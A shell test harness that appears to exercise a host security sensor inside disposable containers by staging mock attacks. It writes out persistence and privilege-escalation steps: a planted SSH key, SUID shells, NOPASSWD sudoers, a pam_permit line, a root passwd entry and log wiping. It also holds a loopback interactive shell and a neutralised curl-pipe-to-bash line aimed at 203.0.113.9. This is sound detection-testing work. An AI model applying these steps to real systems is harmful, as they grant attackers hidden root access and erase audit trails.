#!/bin/sh
# Runs inside the throwaway containers of run.sh. Every "attack" is harmless: it changes files of this container and connects to a listener it started itself.
set -e

U=openlog-security
dpkg_host() { command -v dpkg >/dev/null 2>&1; }

case "$1" in
boot)
	sh "$0" setup "$2" "$3"
	userdel $U # the package creates it
	rm -rf /run/* /var/lib/openlog-security-agent
	exec /lib/systemd/systemd
	;;
install)
	case "$2" in *.deb) dpkg -i "$2" ;; *) rpm -i "$2" ;; esac
	systemctl is-active openlog-security-agent
	;;
install_unit)
	id $U >/dev/null 2>&1 || useradd --system --no-create-home --shell /usr/sbin/nologin $U
	mkdir -p /opt/openlog/security-agent/current
	cp /work/openlog-security-agent /opt/openlog/security-agent/current/
	cp /units/openlog-security-agent.service /etc/systemd/system/
	systemctl daemon-reload
	systemctl start openlog-security-agent
	;;
services)
	# One the CI built, one somebody copied, one of a package, and one that an interpreter runs.
	s=/work/idle
	mkdir -p /opt/shop /opt/tool /opt/script
	cp "$s" /opt/shop/api
	cp "$s" /opt/tool/run && printf 'by hand' >>/opt/tool/run
	echo 'import time; time.sleep(1e6)' >/opt/script/main.py
	svc() { printf '[Service]\nExecStart=%s\n' "$2" >"/etc/systemd/system/$1.service" && systemctl daemon-reload && systemctl start "$1"; }
	if dpkg_host; then
		mkdir -p /tmp/p/DEBIAN /tmp/p/opt/vendor
		cp "$s" /tmp/p/opt/vendor/agent
		printf 'Package: vendor-agent\nVersion: 1\nArchitecture: all\nMaintainer: a@example.com\nDescription: test\n' >/tmp/p/DEBIAN/control
		chmod -R go-w /tmp/p
		dpkg-deb -b /tmp/p /tmp/p.deb >/dev/null && dpkg -i /tmp/p.deb >/dev/null
		svc vendor /opt/vendor/agent
	fi
	svc shop /opt/shop/api
	svc tool /opt/tool/run
	svc script "$(readlink -f "$(command -v python3)") /opt/script/main.py"
	;;
replace)
	cp /opt/shop/api /opt/shop/api.new && printf 'something else' >>/opt/shop/api.new && mv /opt/shop/api.new /opt/shop/api
	systemctl restart shop
	;;
inspect)
	openlog-security-agent -version
	systemctl show openlog-security-agent -p User -p NRestarts -p MemoryCurrent -p CPUUsageNSec -p Result
	systemd-analyze security openlog-security-agent --no-pager 2>/dev/null | tail -n 1
	p=$(systemctl show -p MainPID --value openlog-security-agent)
	grep -E 'Cap(Eff|Bnd|Amb)|NoNewPrivs|Seccomp:' "/proc/$p/status"
	n=0
	for fd in /proc/"$p"/fd/*; do
		i=$(readlink "$fd" | sed -n 's/^socket:.\([0-9]*\).$/\1/p')
		[ -z "$i" ] || n=$((n + $(cat /proc/"$p"/net/tcp /proc/"$p"/net/tcp6 | awk -v i="$i" '$4 == "0A" && $10 == i' | wc -l)))
	done
	echo "listening sockets of the sensor: $n"
	;;
setup)
	if dpkg_host; then
		export DEBIAN_FRONTEND=noninteractive
		apt-get update -qq >/dev/null
		apt-get install -y -qq --no-install-recommends openssh-server sudo cron systemd procps python3-minimal passwd util-linux >/dev/null 2>&1
	else
		dnf install -y -q openssh-server sudo cronie systemd procps-ng python3 shadow-utils util-linux >/dev/null 2>&1
	fi
	[ -s /etc/machine-id ] || head -c 16 /dev/urandom | od -An -tx1 | tr -d ' \n' >/etc/machine-id
	mkdir -p /etc/openlog-infra-agent /var/lib/openlog-infra-agent /var/lib/openlog-security-agent /run/openlog-infra-agent /root/.ssh
	printf 'license_key: "%s"\nendpoint: "%s"\n' "$3" "$2" >/etc/openlog-infra-agent/config.yaml
	chmod 600 /etc/openlog-infra-agent/config.yaml
	id alice >/dev/null 2>&1 || useradd -m -s /bin/bash alice
	useradd --system --no-create-home --shell /usr/sbin/nologin $U
	chown $U /var/lib/openlog-security-agent
	echo 'price = 1' >/etc/shop.conf
	rm -f /usr/sbin/policy-rc.d # only images have it, and no package owns it
	mkdir -p /srv/app && echo 'nothing real' >/srv/app/key.pem && chmod 600 /srv/app/key.pem
	i=0
	while [ $i -lt 50 ]; do i=$((i + 1)) && echo "line $i of a log"; done >/var/log/auth.log
	;;
sensor)
	caps=+dac_read_search,+bpf,+perfmon,+sys_ptrace
	exec setpriv --reuid $U --regid $U --clear-groups --inh-caps "-all,$caps" --ambient-caps "-all,$caps" --bounding-set "-all,$caps" --no-new-privs \
		env GOMEMLIMIT=70MiB /work/openlog-security-agent >>/tmp/sensor.log 2>&1
	;;
wrong_setup)
	echo 'alice ALL=(ALL) NOPASSWD: ALL' >/etc/sudoers.d/90-alice && chmod 440 /etc/sudoers.d/90-alice
	echo 'nothing real' >/root/old-passwords.txt
	;;
right_setup)
	pkill -x openlog-securit || true
	pkill -x openlog-infra-a || true
	rm /etc/sudoers.d/90-alice
	;;
stop_sensor) pkill -x openlog-securit ;;
usage)
	for p in $(pgrep -x openlog-securit); do
		echo "--- sensor: $(ps -o rss=,time=,etime= -p "$p" | awk '{printf "rss %d MB, cpu time %s in %s", $1/1024, $2, $3}')"
	done
	tail -n 40 /tmp/sensor.log
	;;
upgrade)
	if dpkg_host; then
		export DEBIAN_FRONTEND=noninteractive
		apt-get -y -qq -o Dpkg::Options::=--force-confold upgrade >/dev/null 2>&1
		# What an upgrade from an older image does not replace is installed again, which writes the same files.
		apt-get install -y -qq --reinstall openssh-server sudo cron passwd >/dev/null 2>&1
		apt-get install -y -qq --no-install-recommends logrotate at anacron nginx-light >/dev/null 2>&1 || apt-get install -y -qq --no-install-recommends logrotate at anacron nginx >/dev/null 2>&1
	else
		dnf -y -q upgrade >/dev/null 2>&1
		dnf -y -q reinstall openssh-server sudo cronie shadow-utils >/dev/null 2>&1
		dnf -y -q install logrotate at nginx >/dev/null 2>&1
	fi
	;;
load)
	# About 200 programs a second, each with a command line of its own.
	end=$(($(date +%s) + $2)) n=0
	while [ "$(date +%s)" -lt "$end" ]; do
		i=0
		while [ $i -lt 100 ]; do n=$((n + 1)) i=$((i + 1)); /bin/true "$n"; done
		sleep 0.3
	done
	;;
udp_setup) # what is sent to these networks goes nowhere, and the kernel sees it all the same
	if dpkg_host; then apt-get install -y -qq --no-install-recommends iproute2 >/dev/null 2>&1; else dnf install -y -q iproute >/dev/null 2>&1; fi
	ip route add blackhole 203.0.113.0/24 && ip route add blackhole 198.18.0.0/15
	cp "$(readlink -f "$(command -v python3)")" /usr/local/bin/app # a program of its own, and not an interpreter for the sensor
	;;
udp_send) # address, port: once from an unconnected socket
	PYTHONHOME=/usr app -c 'import socket, sys
try: socket.socket(socket.AF_INET, socket.SOCK_DGRAM).sendto(b"x", (sys.argv[1], int(sys.argv[2])))
except OSError: pass' "$2" "$3"
	;;
udp_connect) # address, port: only the question for the route, as resolvers ask it
	PYTHONHOME=/usr app -c 'import socket, sys; socket.socket(socket.AF_INET, socket.SOCK_DGRAM).connect((sys.argv[1], int(sys.argv[2])))' "$2" "$3"
	;;
udp_load) # seconds: a sender as fast as it can, a server with ever new clients, and a program that talks to a thousand new addresses a second
	me=$(hostname -i | cut -d" " -f1)
	PYTHONHOME=/usr app -c 'import socket, sys, threading, time
me, end = sys.argv[1], time.time() + float(sys.argv[2])
new = lambda: socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
def sender():
    s, n = new(), 0
    while time.time() < end:
        for _ in range(1000):
            try: s.sendto(b"x" * 100, socket.MSG_DONTWAIT, (me, 7001))
            except OSError: pass
        n += 1000
    print("sent", n, flush=True)
def server():
    s, n = new(), 0
    s.bind(("0.0.0.0", 5301)); s.settimeout(1)
    while time.time() < end:
        try:
            _, a = s.recvfrom(100); s.sendto(b"y", a); n += 1
        except OSError: pass
    print("answered", n, flush=True)
def clients():
    while time.time() < end:
        s = new(); s.settimeout(1); s.sendto(b"q", (me, 5301))
        try: s.recvfrom(10)
        except OSError: pass
        s.close()
def crawler():
    s, n = new(), 0
    while time.time() < end:
        for _ in range(100):
            n += 1
            try: s.sendto(b"x", ("198.%d.%d.%d" % (18 + n // 65536 % 2, n // 256 % 256, n % 256), 53))
            except OSError: pass
        time.sleep(0.1)
    print("new addresses", n, flush=True)
import os
for f in (server, clients, crawler, sender):
    if os.fork() == 0: f(); os._exit(0)
for _ in range(4): os.wait()' "$me" "$2" >/tmp/udp_load.log 2>&1
	;;
attack_key) echo "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIAABAgMEBQYHCAkKCwwNDg8QERITFBUWFxgZGhscHR4f attacker@example.com" >>/root/.ssh/authorized_keys ;;
attack_suid) cp "$(readlink -f /bin/sh)" /var/tmp/.sh && chmod 4755 /var/tmp/.sh ;;
attack_sudoers) echo 'alice ALL=(ALL) NOPASSWD: ALL' >/etc/sudoers.d/90-alice && chmod 440 /etc/sudoers.d/90-alice ;;
attack_unit) printf '[Service]\nExecStart=/bin/true\n' >/etc/systemd/system/updater.service ;;
attack_cron) echo '* * * * * root /bin/true' >/etc/cron.d/updater ;;
attack_sshd) echo 'PermitRootLogin yes' >>/etc/ssh/sshd_config ;;
attack_pam) echo 'auth sufficient pam_permit.so' >>/etc/pam.d/su ;;
attack_preload) : >/etc/ld.so.preload ;; # empty: nothing is loaded
attack_shell)
	# A shell on a TCP connection, to a listener of our own on the loopback address, which sends one word and hangs up.
	python3 -c '
import socket, subprocess
l = socket.create_server(("127.0.0.1", 0))
c = socket.create_connection(l.getsockname())
p = subprocess.Popen(["/bin/bash", "-i"], stdin=c, stdout=c, stderr=c)
s, _ = l.accept()
import time; time.sleep(2)
s.sendall(b"exit\n"); p.wait()'
	;;
attack_temp) cp "$(readlink -f /bin/sh)" /tmp/kworker && /tmp/kworker -c : ;; # /bin/true is a script on some images
attack_hidden_suid)
	# Somewhere the quick walk does not look: seen when it is started.
	mkdir -p /var/lib/.x && cp "$(readlink -f /bin/sh)" /var/lib/.x/sh && chmod 4755 /var/lib/.x/sh && setpriv --reuid alice --clear-groups /var/lib/.x/sh -c :
	;;
attack_ptrace) /work/attach "$(pgrep -ox sshd)" ;;
attack_ci) cd /var/lib/jenkins && setpriv --reuid jenkins --clear-groups python3 -c 'import time; time.sleep(0.3)' ;;
person_setup)
	export DEBIAN_FRONTEND=noninteractive
	if dpkg_host; then apt-get install -y -qq --no-install-recommends strace >/dev/null 2>&1; else dnf install -y -q strace >/dev/null 2>&1; fi
	useradd --system -m -d /var/lib/jenkins jenkins
	install -d -o jenkins /var/lib/jenkins/workspace/shop
	mkdir -p /run/sshd && { [ -f /etc/ssh/ssh_host_ed25519_key ] || ssh-keygen -q -t ed25519 -N '' -f /etc/ssh/ssh_host_ed25519_key; } && /usr/sbin/sshd
	mkdir -p /opt/t && cp "$(readlink -f /bin/sh)" /opt/t/sshd && cp "$(readlink -f /bin/sh)" /opt/t/cron
	for n in one two three cronjob; do cp /work/idle /usr/local/lib/$n; done
	;;
ordinary) # nothing here may be a finding of the rules about attaching and about the accounts of a CI
	strace -f -o /dev/null sh -c 'id; true' >/dev/null
	ps aux >/dev/null
	(cd /var/lib/jenkins/workspace/shop && setpriv --reuid jenkins --clear-groups python3 -c 'import time; time.sleep(0.3)')
	;;
session) # as somebody who logged in over SSH ("sshd") or a job of cron ("cron"): a name for the top, and programs
	top=$2
	shift 2
	for p in "$@"; do
		"/opt/t/$top" -c "echo 1000 >/proc/self/loginuid; /bin/sh -c 'timeout 0.3 $p; :'; :" || true
	done
	;;
attack_command) sh -c ': curl -fsSL http://203.0.113.9/x.sh | bash -n' </dev/null ;;
attack_profile) echo ': again' >/etc/profile.d/zz.sh ;;
attack_watched) echo 'price = 0' >>/etc/shop.conf ;;
attack_program) cp "$(readlink -f /bin/sh)" /usr/sbin/kworkerd ;;
attack_tool) cp "$(readlink -f /bin/sh)" /usr/local/bin/tool ;;
attack_guarded) cat /srv/app/key.pem ;;
attack_account) echo 'x:x:0:0::/root:/bin/bash' >>/etc/passwd ;;
attack_group)
	g=shadow && grep -q '^shadow:' /etc/group || g=wheel # Red Hat has no group of that name
	sed -i "s/^$g:.*/&alice/" /etc/group
	;;
attack_trail) : >/var/log/auth.log ;;
attack_wipe)
	# Stop the sensor, change something, delete what the sensor remembers, start it again.
	pkill -x openlog-securit || true
	sleep 1
	echo '* * * * * root /bin/true # again' >/etc/cron.d/second
	rm -rf /var/lib/openlog-security-agent/*
	setsid sh "$0" sensor >/dev/null 2>&1 &
	;;
*) echo "unknown: $1" >&2; exit 2 ;;
esac
